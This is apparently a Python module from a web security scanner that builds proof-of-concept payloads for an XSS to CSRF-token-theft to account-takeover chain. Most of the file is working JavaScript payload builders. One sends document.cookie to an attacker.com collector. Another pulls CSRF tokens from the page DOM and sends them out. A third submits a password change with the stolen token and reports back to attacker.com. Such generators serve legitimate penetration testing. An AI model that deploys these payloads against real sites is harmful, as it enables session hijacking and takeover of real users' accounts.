"""XSS -> CSRF Token Steal -> Account Takeover zinciri executor'u (PoC payload kurucular).

websecure.core.chain_reactor paketinin parçası (O3 bölme; ChainExploitRunner bu
mixin'lerden oluşur — metot gövdeleri değişmedi)."""
from __future__ import annotations

from typing import (
    Any,
    Dict,
    Optional,
)
from websecure.core.chain_reactor._model import (
    ChainNode,
    ChainPath,
    _logger,
)
from websecure.core.chain_reactor._exec_base import _ExecutorBase


class _XSSATOExecutor(_ExecutorBase):
    """XSS -> CSRF Token Steal -> Account Takeover zinciri executor'u (PoC payload kurucular)."""

    def _exec_xss_csrf_ato(
        self,
        path: "ChainPath",
        nodes: Dict[str, "ChainNode"],
    ) -> Optional[Dict[str, Any]]:
        """
        Execute XSS -> CSRF Token Steal -> Account Takeover chain.

        Steps:
        1. Generate cookie-steal XSS PoC payload (document.cookie exfil).
        2. Generate CSRF token extraction XSS payload via DOM read.
        3. Build a full CSRF ATO request using stolen token.
        4. Document the complete ATO chain with all PoC payloads.
        """
        xss_node = next(
            (nodes[nid] for nid in path.node_ids if "xss" in nodes[nid].vuln_type.lower()),
            None,
        )
        csrf_node = next(
            (
                nodes[nid]
                for nid in path.node_ids
                if "csrf" in nodes[nid].vuln_type.lower()
            ),
            None,
        )
        if not xss_node:
            return None

        url = xss_node.url
        param = xss_node.raw.get("parameter", xss_node.raw.get("param", "q"))
        xss_payload = xss_node.raw.get("payload", '<script>alert(1)</script>')
        csrf_url = csrf_node.url if csrf_node else url

        # --- Step 1: Cookie steal PoC ---
        cookie_steal_poc = self._build_cookie_steal_payload(url)

        # --- Step 2: CSRF token extraction payload ---
        csrf_token_poc = self._build_csrf_token_steal_payload(csrf_url)

        # --- Step 3: Full ATO payload combining both ---
        ato_chain_poc = self._build_ato_chain_payload(url, csrf_url, param)

        # --- Try XSSToATOChain integration if available ---
        xss_ato_pocs: Dict[str, Any] = {}
        try:
            from websecure.scanners.xss import XSSToATOChain
            # generate_poc is an instance method — must instantiate first
            ato = XSSToATOChain().generate_poc(url, param, xss_payload)
            xss_ato_pocs = ato.get("pocs", {})
        except Exception as exc:
            _logger.debug(f"[ChainExploitRunner] XSSToATOChain integration: {exc!r}")

        return {
            "type": "XSS→CSRF→ATO Chain",
            "xss_url": url,
            "xss_param": param,
            "csrf_url": csrf_url,
            "cookie_steal_poc": cookie_steal_poc,
            "csrf_token_steal_poc": csrf_token_poc,
            "full_ato_chain_poc": ato_chain_poc,
            "xss_scanner_pocs": xss_ato_pocs,
            "impact": (
                "Account Takeover via XSS+CSRF: cookie theft, CSRF token extraction, "
                "password/email change, session hijacking"
            ),
            "ato_chain_steps": [
                f"1. Inject cookie-steal payload into {url} (param={param})",
                "2. Victim browses to injected URL — cookies sent to attacker",
                "3. CSRF token extracted from page DOM via XSS",
                f"4. CSRF request sent to {csrf_url} with victim session + stolen token",
                "5. Password/email changed — account fully taken over",
            ],
        }

    @staticmethod
    def _build_cookie_steal_payload(target_url: str) -> str:
        """Build an XSS payload that exfiltrates session cookies."""
        collector = "https://attacker.com/collect"
        return (
            f'<script>'
            f'var i=new Image();'
            f'i.src="{collector}?c="+encodeURIComponent(document.cookie)+'
            f'"&u="+encodeURIComponent(location.href);'
            f'</script>'
        )

    @staticmethod
    def _build_csrf_token_steal_payload(csrf_url: str) -> str:
        """
        Build an XSS payload that reads the CSRF token from the DOM
        and exfiltrates it, then sends a password-change request.
        """
        return (
            "<script>"
            "(function(){"
            "  var xhr=new XMLHttpRequest();"
            f" xhr.open('GET','{csrf_url}',false);"
            "  xhr.send();"
            "  var doc=new DOMParser().parseFromString(xhr.responseText,'text/html');"
            "  var tok=(doc.querySelector('[name=csrf_token]')||"
            "            doc.querySelector('[name=_token]')||"
            "            doc.querySelector('[name=csrfmiddlewaretoken]')||"
            "            {value:''}).value;"
            "  var i=new Image();"
            "  i.src='https://attacker.com/token?t='+encodeURIComponent(tok);"
            "})();"
            "</script>"
        )

    @staticmethod
    def _build_ato_chain_payload(xss_url: str, csrf_url: str, param: str) -> str:
        """
        Build a complete ATO chain payload that:
        1. Fetches the password-change form to grab the CSRF token.
        2. Submits a password-change request with the stolen token.
        """
        return (
            "<script>"
            "(function(){"
            "  var xhr1=new XMLHttpRequest();"
            f" xhr1.open('GET','{csrf_url}',false);"
            "  xhr1.send();"
            "  var doc=new DOMParser().parseFromString(xhr1.responseText,'text/html');"
            "  var sel=['[name=csrf_token]','[name=_token]','[name=csrfmiddlewaretoken]',"
            "           '[name=authenticity_token]','[name=__RequestVerificationToken]'];"
            "  var tok='';"
            "  for(var i=0;i<sel.length;i++){"
            "    var el=doc.querySelector(sel[i]);if(el){tok=el.value;break;}"
            "  }"
            "  var xhr2=new XMLHttpRequest();"
            f" xhr2.open('POST','{csrf_url}',true);"
            "  xhr2.setRequestHeader('Content-Type','application/x-www-form-urlencoded');"
            "  xhr2.withCredentials=true;"
            "  xhr2.send("
            "    'new_password=H4ck3d!2024&confirm_password=H4ck3d!2024&csrf_token='+tok+"
            "    '&_token='+tok+'&csrfmiddlewaretoken='+tok"
            "  );"
            "  var img=new Image();"
            "  img.src='https://attacker.com/ato?status='+xhr2.status+'&csrf='+tok;"
            "})();"
            "</script>"
        )
